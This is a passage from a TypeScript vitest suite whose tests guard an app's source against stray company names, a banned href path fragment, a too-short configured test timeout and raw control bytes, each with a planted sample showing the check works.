   * and so proved nothing. What it did contain, until this suite existed, was
   * `name: 'Royal Mail Shipping'`, `'Stripe Payments'` and `'Mailchimp Lists'`
   * in `add-ons/registry.ts`: three real firms named in host source for
   * integrations that do not exist. They are descriptions now (`shelf.ts`).
   *
   * So the grep is widened to the firms a print works would plausibly reach
   * for, and pointed at PRODUCTION SOURCE OUTSIDE `vendor/`. The vendored
   * halves are the add-ons themselves and name their own companies
   * nominatively, with a `TRADEMARKS.md` beside the claim in their own repos.
   */
  const COMPANIES =
    /\b(dhl|canva|royal ?mail|stripe|mailchimp|fedex|ups|dpd|hermes|paypal|klarna|sendgrid|shopify)\b/i;

  /** The three lines `registry.ts` is allowed to have, and no others. */
  const IMPORT_LINE = /^import \{ register as \w+ \} from '\.\/vendor\/[a-z-]+\/index\.ts';$/;

  /**
   * The one sentence the customer side says by name ("Made it in Canva?
   * Download it as PDF Print"): the artwork
   * step's two `shop.artwork.export.*` lines, in each language. It points the
   * customer at an export, and no Canva integration ships.
   */
  const RULED_LINE = /^"shop\.artwork\.export\.(title|body)": /;

  /**
   * The demo card lists the add-ons a works may switch on by their marketplace
   * keys and names (`shipping-dhl`, "DHL Shipping"), as the marketplace does:
   * a line of the demo's that names the add-on by its key, and no other.
   */
  const ADD_ON_KEY_LINE = /shipping-dhl/;

  /**
   * Paying online: the two payment services Adminium's own payment add-ons
   * connect, named plainly where a customer is told whose page they will pay
   * on (`pay.where`, in each language), and where the works' ticket spells a
   * payment's service as the service spells itself (`serviceName`). No
   * integration ships in this app: the payment is Adminium's.
   */
  const PAY_LINE = (file: string, line: string): boolean =>
    (file.startsWith("translations/") && /^"pay\.where": /.test(line)) || (file === "studio/payment.ts" && /^if \(plain === "(stripe|paypal)"\) return "(Stripe|PayPal)";$/.test(line));

  it('mentions one only where an add-on bundle is imported', () => {
    const own = [...SHIPPED.filter((file) => !file.includes(`/vendor/`)), ...SCREEN_WORDS];
    expect(SCREEN_WORDS.length, 'no words file was read').toBeGreaterThanOrEqual(24);
    const offenders = own.flatMap((file) =>
      (isWords(file) ? read(file) : codeOf(file))
        .split('\n')
        .map((line) => line.trim())
        .filter((line) => COMPANIES.test(line) && !IMPORT_LINE.test(line) && !(isWords(file) && RULED_LINE.test(line)) && !(named(file).startsWith("demo/") && ADD_ON_KEY_LINE.test(line)) && !PAY_LINE(named(file), line))
        .map((line) => `${named(file)} · ${line}`),
    );
    expect(offenders).toEqual([]);
  });

  it('would notice a company name put back on the shelf', () => {
    // The guard is an absence; this is it biting on the exact defect it closes.
    expect(COMPANIES.test("    name: 'Royal Mail Shipping',")).toBe(true);
    expect(COMPANIES.test("    name: 'A second delivery company',")).toBe(false);
    // And the one allowance is narrow: a path, not a display string.
    expect(IMPORT_LINE.test("import { register as shippingDhl } from './vendor/shipping-dhl/index.ts';")).toBe(true);
    expect(IMPORT_LINE.test("const carrier = 'DHL';")).toBe(false);
  });
});

describe('no path a banned grep would find', () => {
  it('writes no href containing the banned fragment', () => {
    const offenders = SHIPPED.filter((file) => /href=["'][^"']*\/mo/.test(codeOf(file)));
    expect(offenders.map(relative)).toEqual([]);
  });
});

/**
 * THE DOCUMENTED COMMAND IS THE ONE THAT HAS TO PASS.
 *
 * `npm test` shipped RED on a clean tree for a whole round. Three suites take
 * 7–19 s — they mount the app and crawl it — and nothing configured a timeout,
 * so vitest's 5 s default failed all three. Every one of them passed for the
 * round that wrote them, because that round ran `npx vitest run --testTimeout=…`
 * with its own flags and never ran the command the README gives a reader.
 *
 * The repair is in `vite.config.ts`. This is the part that keeps it there: a
 * config line has no other test, it reads as boilerplate in a diff, and the only
 * person who notices its absence is whoever next runs the documented command.
 */
describe("the test command a reader is given is the one that is configured", () => {
  const config = readFileSync(join(process.cwd(), "vite.config.ts"), "utf8");

  it("gives the suites long enough to finish", () => {
    const declared = /testTimeout:\s*([\d_]+)/.exec(config);
    expect(declared, "vite.config.ts sets no test.testTimeout — see the block there").not.toBe(
      null,
    );
    /*
     * The slowest suite measured about 17 s. Anything under 30 s is a gate that
     * goes red on a loaded CI box, which is the same defect one machine later.
     */
    expect(Number((declared?.[1] ?? "0").replace(/_/g, ""))).toBeGreaterThanOrEqual(30_000);
  });

  it("runs the whole suite, with no flag a reader would have to know", () => {
    // `vitest run` and nothing else. A `--testTimeout` here would be the same
    // defect wearing the fix's clothes: the flag would live in one repo's
    // package.json and the reason for it nowhere.
    const scripts = JSON.parse(readFileSync(join(process.cwd(), "package.json"), "utf8")) as {
      scripts: Record<string, string>;
    };
    expect(scripts.scripts.test).toBe("vitest run");
    expect(readFileSync(join(process.cwd(), "README.md"), "utf8")).toContain("npm test");
  });
});


/**
 * ── EVERY SOURCE FILE IS TEXT, OR THE TOOLS STOP READING IT ─────────────────
 *
 * [Added 2026-08-12, with the eight raw bytes it found in this repo's own
 * `i18n/reviewedCopy.test.ts`.]
 *
 * The rule and the argument for it are in `testing/encoding.ts`, which is the
 * add-on monorepo's copy byte for byte — the same arrangement `testing/purity.ts`
 * and `testing/egress.ts` are under, and `host-mirror.test.ts` fails on any
 * difference. It is imported rather than restated for the reason
 * `shared-rule.test.ts` gives: a scanner kept one-per-repo is not one rule, it
 * is N rules that agree until the day one of them is repaired.
 *
 * What is decided HERE is only which files it is pointed at: everything this
 * suite already walks, which is `.ts` and `.tsx` under `src/` — the vendored
 * add-ons included, since that is where a re-sync would bring a raw byte back
 * in. Stylesheets are outside this walk and so outside this rule.
 */
describe('every source file is text a tool will read', () => {
  it('writes control characters as escapes, never as raw bytes', () => {
    const offenders = ALL.flatMap((file) =>
      rawControlOffences(file.slice(SRC.length), readFileSync(file, 'utf8')),
    );
    expect(offenders, `\n${RAW_CONTROL_EXPLANATION}\n${offenders.join('\n')}\n`).toEqual([]);
  });

  it('would report one, which is what makes the absence worth reading', () => {
    // Driven over the scanner rather than over `src/`, so this stays true on a
    // day every file is clean — which is every day until somebody pastes one.
    const planted = `const k = \`a${String.fromCharCode(0)}b\`;\nconst j = 'x${String.fromCharCode(1)}y';`;
    expect(rawControlsIn(planted).map((hit) => hit.label)).toEqual(['U+0000', 'U+0001']);
    expect(rawControlsIn(planted).map((hit) => hit.line)).toEqual([1, 2]);
    // And the escaped spelling of the same two strings is not a finding.
    expect(rawControlsIn(String.raw`const k = 'a\x00b', j = 'x\x01y';`)).toEqual([]);
    // Tabs and newlines are text, not findings.
    expect(rawControlsIn('a\tb\r\nc')).toEqual([]);
  });
});
